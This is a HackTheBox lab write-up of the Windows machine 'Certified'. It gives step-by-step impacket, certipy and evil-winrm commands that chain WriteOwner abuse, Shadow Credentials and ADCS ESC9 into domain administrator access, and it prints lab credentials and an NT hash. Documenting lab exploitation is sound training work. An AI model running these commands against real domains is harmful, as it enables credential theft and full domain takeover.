---
title: HackTheBox | Certified
description: Writeup of the medium-rated Windows Active Directory machine Certified from HackTheBox, chaining ACL abuse, Shadow Credentials and ADCS ESC9.
date: 2024-11-17 12:00:00 +0100
categories: [Active Directory, Machines]
tags: [Active Directory, HackTheBox, Windows, ADCS, ESC9, WriteOwner, Shadow Credentials, GenericAll, certipy, BloodHound, Kerberos]
image:
  path: /assets/img/ad-certified/certified.webp
---

<div class="writeup medium" markdown="1">

> **Certified** is a medium-rated Windows Active Directory machine on HackTheBox, given as an assumed breach with `judith.mader`. It's a pure ACL-to-ADCS chain: judith has `WriteOwner` over the `Management` group, which has `GenericWrite` over `management_svc`. I abuse that to add a Shadow Credential and recover `management_svc`, who has `GenericAll` over `ca_operator`. Finally, an **ADCS ESC9** misconfiguration lets me swap `ca_operator`'s UPN to `Administrator`, enroll a certificate, and authenticate as the domain Administrator.
{: .prompt-info }

<div class="wu-meta" markdown="0">
  <div><span class="k">Target</span><span class="v">DC01.certified.htb</span></div>
  <div><span class="k">OS</span><span class="v">Windows Server 2019</span></div>
  <div><span class="k">Difficulty</span><span class="v">Medium</span></div>
  <div><span class="k">Given creds</span><span class="v">judith.mader (assumed breach)</span></div>
  <div><span class="k">Key path</span><span class="v">WriteOwner → Shadow Creds → ADCS ESC9</span></div>
</div>

## Reconnaissance

### Port scan

```bash
$ nmap -p- -T4 10.10.11.41
$ nmap -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,... -sC -sV -oN nmap.txt 10.10.11.41
PORT     STATE SERVICE       VERSION
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: certified.htb)
445/tcp  open  microsoft-ds
636/tcp  open  ssl/ldap      ... commonName=DC01.certified.htb
5985/tcp open  http          (WinRM)
Service Info: Host: DC01; OS: Windows
```

A **domain controller** (`DC01.certified.htb`, Windows Server 2019). The box is an assumed breach, so we start with `judith.mader` / `judith09`.

### SMB enumeration

With judith's credentials I enumerated shares (defaults only), users and the password policy (no lockout):

![SMB shares](/assets/img/ad-certified/01-shares.webp)
_Only default shares are present._

![Domain users](/assets/img/ad-certified/02-users.webp)
_The domain's user accounts._

![Password policy](/assets/img/ad-certified/04-pass-policy.webp)
_No account lockout threshold._

### Kerberos

No account is AS-REP roastable. `management_svc` has an SPN, so it's Kerberoastable, but the ticket doesn't crack against rockyou, so that's a dead end on its own:

![management_svc is Kerberoastable](/assets/img/ad-certified/05-kerberoast-spn.webp)
_`management_svc` has an SPN set._

![Requesting the service ticket](/assets/img/ad-certified/06-kerberoast-request.webp)
_The ticket is requested but does not crack._

## ACL abuse

BloodHound maps the real path:

![BloodHound analysis](/assets/img/ad-certified/08-bh-analysis.webp)
_judith → WriteOwner → Management → GenericWrite → management_svc → GenericAll → ca_operator._

- `judith.mader` has **WriteOwner** over the `Management` group.
- `Management` has **GenericWrite** over `management_svc` (Kerberoastable, and in Remote Management Users).
- `management_svc` has **GenericAll** over `ca_operator`.

### Abusing WriteOwner

With WriteOwner, I take ownership of the `Management` group, grant myself full control over it, then add judith as a member:

```bash
$ impacket-owneredit -action write -new-owner judith.mader -target Management certified.htb/judith.mader:judith09
$ impacket-dacledit -action write -rights FullControl -principal judith.mader -target Management certified.htb/judith.mader:judith09
$ net rpc group addmem "Management" "judith.mader" -U "certified.htb/judith.mader%judith09" -S 10.10.11.41
```

![Taking ownership of Management](/assets/img/ad-certified/09-owneredit.webp)
_Setting judith as owner of the Management group._

![Granting FullControl](/assets/img/ad-certified/10-dacledit.webp)
_Writing a full-control ACE for judith._

![Added to Management](/assets/img/ad-certified/11-addmem-1.webp)
_judith is now a member of Management._

## Foothold: management_svc

Now in `Management`, judith inherits `GenericWrite` over `management_svc`. Rather than Kerberoast, I abuse it with **Shadow Credentials** (write `msDS-KeyCredentialLink`) to get the account's NT hash via PKINIT, using `certipy shadow auto`:

```bash
$ certipy shadow auto -account management_svc -dc-ip 10.10.11.41 -u judith.mader@certified.htb -p judith09
```

![Shadow Credentials for management_svc](/assets/img/ad-certified/13-shadow-mgmtsvc.webp)
_`certipy shadow auto` recovers `management_svc`'s NT hash._

- **management_svc NT hash:** `a091c1832bcdd4677c28b5a6a1295584`

That account is in Remote Management Users, so Pass-the-Hash over WinRM works:

```bash
$ evil-winrm -i certified.htb -u management_svc -H 'a091c1832bcdd4677c28b5a6a1295584'
```

![WinRM shell as management_svc](/assets/img/ad-certified/15-evilwinrm-mgmtsvc.webp)
_A shell as `management_svc`._

### GenericAll over ca_operator

`management_svc` has `GenericAll` over `ca_operator`, so the same Shadow Credentials trick gives that account's hash too:

```bash
$ certipy shadow auto -account ca_operator -dc-ip 10.10.11.41 -u management_svc@certified.htb -hashes 'a091c1832bcdd4677c28b5a6a1295584'
```

![Shadow Credentials for ca_operator](/assets/img/ad-certified/16-shadow-caoperator.webp)
_Recovering `ca_operator`'s NT hash._

## Privilege Escalation: ADCS ESC9

`certipy find` flags a vulnerable template (`CertifiedAuthentication`) that `ca_operator` can enroll in, with no security extension: this is **ESC9**.

![certipy find flags ESC9](/assets/img/ad-certified/17-certipy-find-esc9.webp)
_The `CertifiedAuthentication` template is vulnerable (ESC9)._

Because `management_svc` has `GenericAll` over `ca_operator`, I set `ca_operator`'s UPN to `Administrator`, enroll a certificate (which now binds to Administrator), then revert the UPN:

```bash
$ certipy account update -user ca_operator -upn Administrator -hashes 'a091...' -dc-ip 10.10.11.41
$ certipy req -username ca_operator@certified.htb -hashes 'b4b8...' -ca 'certified-DC01-CA' -template 'CertifiedAuthentication' -dc-ip 10.10.11.41
$ certipy account update -user ca_operator -upn ca_operator@certified.htb -hashes 'a091...' -dc-ip 10.10.11.41
```

![Setting the UPN to Administrator](/assets/img/ad-certified/18-upn-admin.webp)
_Changing `ca_operator`'s UPN to `Administrator`._

![Requesting the certificate](/assets/img/ad-certified/19-req-cert.webp)
_Enrolling a certificate as the renamed account._

![Reverting the UPN](/assets/img/ad-certified/20-revert-upn.webp)
_Restoring `ca_operator`'s original UPN._

Authenticating with the issued certificate returns the Administrator NT hash:

```bash
$ certipy auth -pfx administrator.pfx -domain certified.htb
```

![Administrator NT hash via certipy auth](/assets/img/ad-certified/21-certipy-auth-adminhash.webp)
_The certificate authenticates as Administrator and yields the NT hash._

## Objective: Administrator

```bash
$ evil-winrm -i certified.htb -u Administrator -H '<admin-nt-hash>'
```

![Shell as Administrator](/assets/img/ad-certified/23-evilwinrm-admin.webp)
_WinRM shell as Administrator on DC01._

## Attack chain

From the given foothold to domain takeover:

1. Enumerated the domain as `judith.mader` (assumed breach) and loaded BloodHound.
2. Abused `WriteOwner` over `Management`: took ownership, granted full control, and added judith to the group.
3. As a Management member, used the group's `GenericWrite` over `management_svc` to add a Shadow Credential and recover its NT hash, then logged in over WinRM.
4. Used `management_svc`'s `GenericAll` over `ca_operator` for another Shadow Credential.
5. Exploited ADCS **ESC9**: set `ca_operator`'s UPN to Administrator, enrolled a certificate, and reverted the UPN.
6. Authenticated with the certificate for the Administrator hash and logged in over WinRM.

![Certified attack path from judith to domain takeover](/assets/img/ad-certified/certified-attack-chain.svg)
_The full path, from the judith foothold to Administrator._

## Key takeaways

What this box is really teaching:

- WriteOwner is full control in disguise. Owning a group lets you rewrite its DACL and add yourself, inheriting every right the group holds.
- Shadow Credentials beat uncrackable hashes. `GenericWrite`/`GenericAll` over an account plus `msDS-KeyCredentialLink` gives its hash through PKINIT, no cracking needed.
- ADCS templates are domain-takeover surface. ESC9 (no security extension) plus control of an enrollee's UPN lets you mint a certificate for any user, Administrator included.
- Chain the small edges. No single misconfiguration here was game over, but WriteOwner → Shadow Creds → GenericAll → ESC9 walked straight to Domain Admin.

</div>
